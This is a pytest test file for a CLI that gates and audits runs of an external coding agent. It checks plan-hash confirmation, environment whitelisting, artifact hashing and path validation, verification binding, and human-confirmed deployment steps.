    with pytest.raises(SystemExit):
        main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", state["agent_execution_plan"]["plan_sha256"]])
    assert calls == []


def test_execute_agent_second_launch_fails_before_subprocess(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _approved_phase6_plan(monkeypatch, tmp_path, capsys)
    calls = []

    class FakeProcess:
        pid = 4343

    def fake_popen(*args, **kwargs):
        calls.append((args, kwargs))
        return FakeProcess()

    monkeypatch.setattr("hermes_cli.agent_run.subprocess.Popen", fake_popen)

    assert main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", plan["plan_sha256"]]) == 0
    capsys.readouterr()
    with pytest.raises(SystemExit):
        main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", plan["plan_sha256"]])
    assert len(calls) == 1


def test_execute_agent_tampered_plan_fails_before_subprocess(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _approved_phase6_plan(monkeypatch, tmp_path, capsys)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    state["agent_execution_plan"]["argv"] = ["codex", "exec", "tampered"]
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")
    calls = []
    monkeypatch.setattr("hermes_cli.agent_run.subprocess.Popen", lambda *args, **kwargs: calls.append((args, kwargs)))

    with pytest.raises(SystemExit):
        main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", plan["plan_sha256"]])
    assert calls == []


def test_execute_agent_env_only_includes_whitelisted_names(monkeypatch, tmp_path, capsys):
    monkeypatch.setenv("SAFE_TOKEN", "allowed")
    monkeypatch.setenv("SECRET_TOKEN", "blocked")
    _, plan = _approved_phase6_plan(monkeypatch, tmp_path, capsys, env=["SAFE_TOKEN", "MISSING_TOKEN"])
    calls = []

    class FakeProcess:
        pid = 5252

    def fake_popen(*args, **kwargs):
        calls.append((args, kwargs))
        return FakeProcess()

    monkeypatch.setattr("hermes_cli.agent_run.subprocess.Popen", fake_popen)

    assert main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", plan["plan_sha256"]]) == 0
    capsys.readouterr()
    assert calls[0][1]["env"] == {"SAFE_TOKEN": "allowed"}


def _launched_phase7_agent(monkeypatch, tmp_path, capsys, *, pid=6262):
    hermes_home, plan = _approved_phase6_plan(monkeypatch, tmp_path, capsys)

    class FakeProcess:
        def __init__(self, process_pid):
            self.pid = process_pid

    monkeypatch.setattr("hermes_cli.agent_run.subprocess.Popen", lambda *args, **kwargs: FakeProcess(pid))
    assert main(["--json", "execute-agent", "phase6-run", "--confirm-plan-sha256", plan["plan_sha256"]]) == 0
    launch = json.loads(capsys.readouterr().out)
    plan["process_binding"] = launch["process_binding"]
    return hermes_home, plan


def _agent_finish_args(plan, pid, result_json, patch_path, test_log, *, exit_code=0, process_binding=None):
    return [
        "--json",
        "agent-finish",
        "phase6-run",
        "--pid",
        str(pid),
        "--process-binding",
        process_binding if process_binding is not None else plan["process_binding"],
        "--exit-code",
        str(exit_code),
        "--result-json",
        str(result_json),
        "--patch",
        str(patch_path),
        "--test-log",
        str(test_log),
    ]


def _write_phase7_artifacts(plan, *, status="success", malformed=False):
    attempt_dir = Path(plan["artifact_attempt_dir"])
    result_json = attempt_dir / "result.json"
    patch_path = attempt_dir / "patch.diff"
    test_log = attempt_dir / "test.log"
    if malformed:
        result_json.write_text("{not json\n", encoding="utf-8")
    else:
        result_json.write_text(
            json.dumps(
                {
                    "status": status,
                    "summary": "agent completed",
                    "changed_files": ["README.md"],
                    "commands_run": [],
                    "verification": {"status": "not_run"},
                }
            )
            + "\n",
            encoding="utf-8",
        )
    patch_path.write_text("diff --git a/README.md b/README.md\n", encoding="utf-8")
    test_log.write_text("not run by agent-run\n", encoding="utf-8")
    return result_json, patch_path, test_log


def _completed_phase7_run(monkeypatch, tmp_path, capsys, *, pid=7262):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=pid)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    assert main(_agent_finish_args(plan, pid, result_json, patch_path, test_log)) == 0
    capsys.readouterr()
    return hermes_home, plan


def _write_verification_artifacts(hermes_home, *, status="pass", summary="json verification passed", body=None):
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    verification_dir = paths.artifacts_dir / "hermes-verification"
    verification_dir.mkdir(parents=True, exist_ok=True)
    verification_json = verification_dir / "verification.json"
    log_path = paths.logs_dir / "hermes-verification.log"
    agent_result = state.get("agent_result") if isinstance(state.get("agent_result"), dict) else {}
    agent_result_hashes = {
        "result_json_sha256": agent_result.get("result_json_sha256"),
        "patch_sha256": agent_result.get("patch_sha256"),
        "test_log_sha256": agent_result.get("test_log_sha256"),
    }
    data = body if body is not None else {
        "run_id": state["run_id"],
        "phase": 8,
        "status": status,
        "summary": summary,
        "commands_run": [],
        "smoke": True,
        "agent_result_hashes": agent_result_hashes,
    }
    if isinstance(data, str):
        verification_json.write_text(data, encoding="utf-8")
    else:
        verification_json.write_text(json.dumps(data) + "\n", encoding="utf-8")
    log_path.write_text("external verification log\n", encoding="utf-8")
    return verification_json, log_path


def _verification_bind_args(verification_json, log_path, *, result="pass", summary="json verification passed"):
    return [
        "--json",
        "verification-bind",
        "phase6-run",
        "--result",
        result,
        "--summary",
        summary,
        "--verification-json",
        str(verification_json),
        "--log",
        str(log_path),
    ]


def test_agent_finish_refuses_without_agent_process(monkeypatch, tmp_path, capsys):
    hermes_home = tmp_path / "hermes_home"
    hermes_home.mkdir()
    repo = tmp_path / "repo"
    repo.mkdir()
    monkeypatch.setenv("HERMES_HOME", str(hermes_home))
    RunStore(home=hermes_home).create_run(project="demo", repo=str(repo), task="no process", run_id="no-process")

    with pytest.raises(SystemExit):
        main(["--json", "agent-finish", "no-process", "--pid", "1", "--process-binding", "missing", "--exit-code", "0", "--result-json", str(tmp_path / "result.json"), "--patch", str(tmp_path / "patch.diff"), "--test-log", str(tmp_path / "test.log")])


def test_agent_finish_happy_path_records_hashes_state_audit_event(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6262)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)

    assert main(_agent_finish_args(plan, 6262, result_json, patch_path, test_log)) == 0
    result = json.loads(capsys.readouterr().out)

    assert result["stage"] == "CODEX_DONE"
    assert result["result_json_sha256"] == sha256_file(result_json)
    assert result["patch_sha256"] == sha256_file(patch_path)
    assert result["test_log_sha256"] == sha256_file(test_log)
    assert result["execution_enabled"] is False

    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    assert state["stage"] == "CODEX_DONE"
    assert state["agent_result"]["pid"] == 6262
    assert state["agent_result"]["status"] == "success"
    assert state["agent_result"]["plan_sha256"] == plan["plan_sha256"]
    assert state["agent_result"]["execution_enabled"] is False
    assert state["agent_process"]["status"] == "completed"
    assert state["agent_process"]["exit_code"] == 0
    events = [json.loads(line) for line in paths.events_path.read_text(encoding="utf-8").splitlines()]
    completed_events = [event for event in events if event["event_type"] == "AGENT_PROCESS_COMPLETED"]
    assert completed_events
    assert completed_events[-1]["result_json_sha256"] == sha256_file(result_json)
    assert completed_events[-1]["patch_sha256"] == sha256_file(patch_path)
    assert completed_events[-1]["test_log_sha256"] == sha256_file(test_log)
    audit = [json.loads(line) for line in (paths.run_dir / "agent_results.jsonl").read_text(encoding="utf-8").splitlines()]
    assert audit[-1]["result_json_sha256"] == sha256_file(result_json)


@pytest.mark.parametrize(("exit_code", "status"), [(1, "success"), (0, "failure")])
def test_agent_finish_non_success_requires_revision(monkeypatch, tmp_path, capsys, exit_code, status):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6263)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan, status=status)

    assert main(_agent_finish_args(plan, 6263, result_json, patch_path, test_log, exit_code=exit_code)) == 0
    result = json.loads(capsys.readouterr().out)
    assert result["stage"] == "REVISION_REQUIRED"


def test_agent_finish_pid_mismatch_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6264)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    paths, before = RunStore(home=hermes_home).load_state("phase6-run")

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 9999, result_json, patch_path, test_log))

    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after["stage"] == before["stage"]
    assert after["state_version"] == before["state_version"]
    assert "agent_result" not in after


def test_agent_finish_missing_or_wrong_binding_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6268)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    paths, before = RunStore(home=hermes_home).load_state("phase6-run")

    with pytest.raises(SystemExit):
        main(["--json", "agent-finish", "phase6-run", "--pid", "6268", "--exit-code", "0", "--result-json", str(result_json), "--patch", str(patch_path), "--test-log", str(test_log)])
    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6268, result_json, patch_path, test_log, process_binding="wrong"))

    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after["stage"] == before["stage"]
    assert after["state_version"] == before["state_version"]
    assert "agent_result" not in after


def test_agent_finish_artifact_outside_attempt_dir_fails(monkeypatch, tmp_path, capsys):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6265)
    result_json, _, test_log = _write_phase7_artifacts(plan)
    outside_patch = tmp_path / "outside.patch"
    outside_patch.write_text("diff\n", encoding="utf-8")

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6265, result_json, outside_patch, test_log))


def test_agent_finish_symlink_artifact_fails(monkeypatch, tmp_path, capsys):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6269)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    outside_patch = tmp_path / "outside.patch"
    outside_patch.write_text("diff\n", encoding="utf-8")
    patch_path.unlink()
    patch_path.symlink_to(outside_patch)

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6269, result_json, patch_path, test_log))


def test_agent_finish_state_attempt_dir_outside_run_artifacts_fails(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6270)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    outside_attempt = tmp_path / "outside-attempt"
    outside_attempt.mkdir()
    state["agent_process"]["artifact_attempt_dir"] = str(outside_attempt)
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6270, result_json, patch_path, test_log))


def test_agent_finish_missing_or_malformed_result_json_fails(monkeypatch, tmp_path, capsys):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6266)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan, malformed=True)

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6266, result_json, patch_path, test_log))

    result_json.unlink()
    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6266, result_json, patch_path, test_log))


@pytest.mark.parametrize(
    "result_data",
    [
        {"status": "weird", "summary": "agent completed", "changed_files": ["README.md"], "commands_run": [], "verification": {}},
        {"status": "success", "summary": "", "changed_files": ["README.md"], "commands_run": [], "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": ["../README.md"], "commands_run": [], "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": ["/tmp/README.md"], "commands_run": [], "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": ["bad\x00path"], "commands_run": [], "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": "README.md", "commands_run": [], "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": ["README.md"], "commands_run": {}, "verification": {}},
        {"status": "success", "summary": "agent completed", "changed_files": ["README.md"], "commands_run": [], "verification": []},
    ],
)
def test_agent_finish_result_json_invalid_types_fail(monkeypatch, tmp_path, capsys, result_data):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6271)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    result_json.write_text(json.dumps(result_data) + "\n", encoding="utf-8")

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6271, result_json, patch_path, test_log))


def test_agent_finish_duplicate_fails_after_completion(monkeypatch, tmp_path, capsys):
    _, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6272)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)

    assert main(_agent_finish_args(plan, 6272, result_json, patch_path, test_log)) == 0
    capsys.readouterr()
    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6272, result_json, patch_path, test_log))


def test_agent_status_command_is_not_registered(monkeypatch, tmp_path):
    monkeypatch.setenv("HERMES_HOME", str(tmp_path / "hermes_home"))

    with pytest.raises(SystemExit):
        main(["--json", "agent-status", "phase6-run"])


def test_agent_finish_plan_tamper_fails_before_completion(monkeypatch, tmp_path, capsys):
    hermes_home, plan = _launched_phase7_agent(monkeypatch, tmp_path, capsys, pid=6267)
    result_json, patch_path, test_log = _write_phase7_artifacts(plan)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    state["agent_execution_plan"]["argv"] = ["codex", "exec", "tampered"]
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")

    with pytest.raises(SystemExit):
        main(_agent_finish_args(plan, 6267, result_json, patch_path, test_log))

    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after["stage"] == "CODEX_RUNNING"
    assert "agent_result" not in after


def test_verification_bind_refuses_without_agent_result(monkeypatch, tmp_path, capsys):
    hermes_home = tmp_path / "hermes_home"
    hermes_home.mkdir()
    repo = tmp_path / "repo"
    repo.mkdir()
    monkeypatch.setenv("HERMES_HOME", str(hermes_home))
    store = RunStore(home=hermes_home)
    store.create_run(project="demo", repo=str(repo), task="no agent result", run_id="phase6-run")
    paths, state = store.load_state("phase6-run")
    state["stage"] = "CODEX_DONE"
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")
    verification_json, log_path = _write_verification_artifacts(hermes_home)

    before = json.loads(paths.state_path.read_text(encoding="utf-8"))
    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_happy_path_records_hashes_state_audit_event(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7262)
    verification_json, log_path = _write_verification_artifacts(hermes_home)

    assert main(_verification_bind_args(verification_json, log_path)) == 0
    result = json.loads(capsys.readouterr().out)

    assert result["stage"] == "HERMES_VERIFIED"
    assert result["result"] == "pass"
    assert result["verification_json_sha256"] == sha256_file(verification_json)
    assert result["log_sha256"] == sha256_file(log_path)
    assert result["execution_enabled"] is False

    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    agent_result = state["agent_result"]
    verification = state["hermes_verification"]
    assert state["stage"] == "HERMES_VERIFIED"
    assert verification["summary"] == "json verification passed"
    assert verification["verification_json_status"] == "pass"
    assert verification["verification_json_summary"] == "json verification passed"
    assert verification["verification_json_sha256"] == sha256_file(verification_json)
    assert verification["log_sha256"] == sha256_file(log_path)
    assert verification["result_json_sha256"] == agent_result["result_json_sha256"]
    assert verification["patch_sha256"] == agent_result["patch_sha256"]
    assert verification["test_log_sha256"] == agent_result["test_log_sha256"]
    assert verification["agent_result_hashes"] == {
        "result_json_sha256": agent_result["result_json_sha256"],
        "patch_sha256": agent_result["patch_sha256"],
        "test_log_sha256": agent_result["test_log_sha256"],
    }
    assert verification["execution_enabled"] is False
    events = [json.loads(line) for line in paths.events_path.read_text(encoding="utf-8").splitlines()]
    bound_events = [event for event in events if event["event_type"] == "HERMES_VERIFICATION_BOUND"]
    assert bound_events[-1]["previous_state"] == "CODEX_DONE"
    assert bound_events[-1]["next_state"] == "HERMES_VERIFIED"
    assert bound_events[-1]["summary"] == "json verification passed"
    assert bound_events[-1]["verification_json_status"] == "pass"
    assert bound_events[-1]["verification_json_summary"] == "json verification passed"
    assert bound_events[-1]["agent_result_hashes"] == verification["agent_result_hashes"]
    audit = [json.loads(line) for line in (paths.run_dir / "verification_results.jsonl").read_text(encoding="utf-8").splitlines()]
    assert audit[-1]["verification_json_status"] == "pass"
    assert audit[-1]["verification_json_summary"] == "json verification passed"
    assert audit[-1]["agent_result_hashes"]["patch_sha256"] == agent_result["patch_sha256"]
    assert audit[-1]["execution_enabled"] is False


@pytest.mark.parametrize("status", ["fail", "blocked"])
def test_verification_bind_fail_and_blocked_require_revision(monkeypatch, tmp_path, capsys, status):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7263)
    verification_json, log_path = _write_verification_artifacts(hermes_home, status=status)

    assert main(_verification_bind_args(verification_json, log_path, result=status)) == 0
    result = json.loads(capsys.readouterr().out)

    assert result["stage"] == "REVISION_REQUIRED"
    _, state = RunStore(home=hermes_home).load_state("phase6-run")
    assert state["hermes_verification"]["result"] == status


def test_verification_bind_result_mismatch_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7264)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home, status="pass")
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path, result="fail"))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_summary_mismatch_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7270)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home, summary="json summary")
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path, summary="controller summary"))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_run_id_mismatch_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7271)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    agent_result = state["agent_result"]
    body = {
        "run_id": "other-run",
        "phase": 8,
        "status": "pass",
        "summary": "json verification passed",
        "commands_run": [],
        "smoke": True,
        "agent_result_hashes": {
            "result_json_sha256": agent_result["result_json_sha256"],
            "patch_sha256": agent_result["patch_sha256"],
            "test_log_sha256": agent_result["test_log_sha256"],
        },
    }
    verification_json, log_path = _write_verification_artifacts(hermes_home, body=body)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


@pytest.mark.parametrize("phase", [None, 7, "8"])
def test_verification_bind_wrong_phase_fails_before_state_mutation(monkeypatch, tmp_path, capsys, phase):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7272)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    agent_result = state["agent_result"]
    body = {
        "run_id": "phase6-run",
        "status": "pass",
        "summary": "json verification passed",
        "commands_run": [],
        "smoke": True,
        "agent_result_hashes": {
            "result_json_sha256": agent_result["result_json_sha256"],
            "patch_sha256": agent_result["patch_sha256"],
            "test_log_sha256": agent_result["test_log_sha256"],
        },
    }
    if phase is not None:
        body["phase"] = phase
    verification_json, log_path = _write_verification_artifacts(hermes_home, body=body)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


@pytest.mark.parametrize(
    "agent_result_hashes",
    [None, {}, {"result_json_sha256": "wrong", "patch_sha256": "wrong", "test_log_sha256": "wrong"}],
)
def test_verification_bind_wrong_agent_result_hashes_fails_before_state_mutation(monkeypatch, tmp_path, capsys, agent_result_hashes):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7273)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    body = {
        "run_id": "phase6-run",
        "phase": 8,
        "status": "pass",
        "summary": "json verification passed",
        "commands_run": [],
        "smoke": True,
    }
    if agent_result_hashes is not None:
        body["agent_result_hashes"] = agent_result_hashes
    verification_json, log_path = _write_verification_artifacts(hermes_home, body=body)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_phase7_artifact_hash_mismatch_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7265)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    Path(state["agent_result"]["patch"]).write_text("tampered\n", encoding="utf-8")
    verification_json, log_path = _write_verification_artifacts(hermes_home)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_phase7_artifact_outside_run_dir_fails_before_state_mutation(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7274)
    paths, state = RunStore(home=hermes_home).load_state("phase6-run")
    outside_patch = tmp_path / "outside-patch.diff"
    outside_patch.write_text(Path(state["agent_result"]["patch"]).read_text(encoding="utf-8"), encoding="utf-8")
    state["agent_result"]["patch"] = str(outside_patch)
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")
    verification_json, log_path = _write_verification_artifacts(hermes_home)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    assert not (paths.run_dir / "verification_results.jsonl").exists()


def test_verification_bind_artifact_outside_run_dir_fails(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7266)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    _, log_path = _write_verification_artifacts(hermes_home)
    outside_json = tmp_path / "outside-verification.json"
    outside_json.write_text(json.dumps({"status": "pass", "summary": "ok", "commands_run": [], "smoke": True}), encoding="utf-8")
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(outside_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before


def test_verification_bind_symlink_artifact_fails(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7267)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home)
    real_json = tmp_path / "real-verification.json"
    real_json.write_text(verification_json.read_text(encoding="utf-8"), encoding="utf-8")
    verification_json.unlink()
    verification_json.symlink_to(real_json)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before


@pytest.mark.parametrize(
    "body",
    [
        "{not json\n",
        [],
        {"summary": "ok", "commands_run": [], "smoke": True},
        {"status": "weird", "summary": "ok", "commands_run": [], "smoke": True},
        {"status": "pass", "summary": "", "commands_run": [], "smoke": True},
        {"status": "pass", "summary": "ok", "commands_run": {}, "smoke": True},
        {"status": "pass", "summary": "ok", "commands_run": [], "smoke": []},
    ],
)
def test_verification_bind_malformed_or_invalid_verification_json_fails(monkeypatch, tmp_path, capsys, body):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7268)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home, body=body)
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before


def test_verification_bind_duplicate_fails_after_stage_transition(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7269)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home)

    assert main(_verification_bind_args(verification_json, log_path)) == 0
    capsys.readouterr()
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))
    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    audit = (paths.run_dir / "verification_results.jsonl").read_text(encoding="utf-8").splitlines()
    assert len(audit) == 1


def test_verification_bind_duplicate_fails_after_manual_stage_reset(monkeypatch, tmp_path, capsys):
    hermes_home, _ = _completed_phase7_run(monkeypatch, tmp_path, capsys, pid=7275)
    paths, _ = RunStore(home=hermes_home).load_state("phase6-run")
    verification_json, log_path = _write_verification_artifacts(hermes_home)

    assert main(_verification_bind_args(verification_json, log_path)) == 0
    capsys.readouterr()
    state = json.loads(paths.state_path.read_text(encoding="utf-8"))
    state["stage"] = "CODEX_DONE"
    paths.state_path.write_text(json.dumps(state), encoding="utf-8")
    before = json.loads(paths.state_path.read_text(encoding="utf-8"))

    with pytest.raises(SystemExit):
        main(_verification_bind_args(verification_json, log_path))
    after = json.loads(paths.state_path.read_text(encoding="utf-8"))
    assert after == before
    audit = (paths.run_dir / "verification_results.jsonl").read_text(encoding="utf-8").splitlines()
    assert len(audit) == 1


def test_phase4_deployment_closure_is_no_execute(monkeypatch, tmp_path, capsys):
    hermes_home = tmp_path / "hermes_home"
    hermes_home.mkdir()
    repo = tmp_path / "repo"
    repo.mkdir()
    monkeypatch.setenv("HERMES_HOME", str(hermes_home))

    assert main([
        "start",
        "--project",
        "demo",
        "--repo",
        str(repo),
        "--task",
        "phase4 deploy closure",
        "--run-id",
        "phase4-run",
        "--no-execute",
    ]) == 0
    capsys.readouterr()

    assert main(["--json", "verify-gate", "phase4-run", "--result", "pass", "--summary", "tests pass"]) == 0
    verify = json.loads(capsys.readouterr().out)
    assert verify["stage"] == "HERMES_VERIFYING"
    assert verify["execution_enabled"] is False

    assert main(["--json", "review-gate", "phase4-run", "--decision", "approve", "--summary", "minimal diff approved"]) == 0
    review = json.loads(capsys.readouterr().out)
    assert review["stage"] == "READY_TO_MERGE"
    assert review["decision"] == "approve"

    plan = hermes_home / "deployment-plan.md"
    plan.write_text("deploy service api to staging\nrollback: previous image\n", encoding="utf-8")
    assert main([
        "--json",
        "deploy-plan",
        "phase4-run",
        "--service",
        "api",
        "--environment",
        "staging",
        "--plan",
        str(plan),
        "--previous-version",
        "v1",
        "--rollback-command",
        "deploy api v1",
        "--smoke-command",
        "curl /health",
    ]) == 0
    deploy_plan = json.loads(capsys.readouterr().out)
    assert deploy_plan["deploy_id"].startswith("deploy-")
    assert deploy_plan["plan_sha256"] == hashlib.sha256(plan.read_bytes()).hexdigest()
    assert deploy_plan["execution_enabled"] is False

    assert main(["--json", "deploy-lock", "phase4-run", "--service", "api"]) == 0
    lock = json.loads(capsys.readouterr().out)
    assert lock["locked"] is True
    assert Path(lock["lock_path"]).exists()

    assert main(["--json", "request-deploy", "phase4-run", "--operation", "deploy", "--risk", "R4", "--reason", "production deploy gate"]) == 0
    decision = json.loads(capsys.readouterr().out)
    assert decision["requires_human"] is True
    assert decision["confirmation_code"]
    assert decision["execution_enabled"] is False

    assert main(["--json", "smoke-result", "phase4-run", "--result", "pass", "--summary", "health ok"]) == 0
    smoke = json.loads(capsys.readouterr().out)
    assert smoke["result"] == "pass"

    assert main(["--json", "monitor-window", "phase4-run", "--minutes", "30", "--summary", "watch errors"]) == 0
    monitor = json.loads(capsys.readouterr().out)
    assert monitor["monitor_minutes"] == 30
    assert monitor["retain_artifacts"] is True

    store = RunStore(home=hermes_home)
    paths, state = store.load_state("phase4-run")
    assert state["pending_decision"]["operation"] == "deploy"
    assert state["deployment_plan"]["service"] == "api"
    assert state["smoke_result"]["result"] == "pass"
    assert (paths.run_dir / "deploy" / "api.lock").exists()
    assert (paths.run_dir / "deployments.jsonl").exists()
    events = [json.loads(line)["event_type"] for line in paths.events_path.read_text(encoding="utf-8").splitlines()]
    assert "VERIFY_GATE_RECORDED" in events
    assert "REVIEW_GATE_RECORDED" in events
    assert "DEPLOYMENT_PLAN_BOUND" in events
    assert "DEPLOY_DECISION_REQUESTED" in events
    assert "SMOKE_RESULT_RECORDED" in events
    assert "MONITOR_WINDOW_RECORDED" in events


def _create_review_packet_run(monkeypatch, tmp_path, capsys):
    hermes_home = tmp_path / "hermes_home"
    hermes_home.mkdir()
    repo = tmp_path / "repo"
    repo.mkdir()
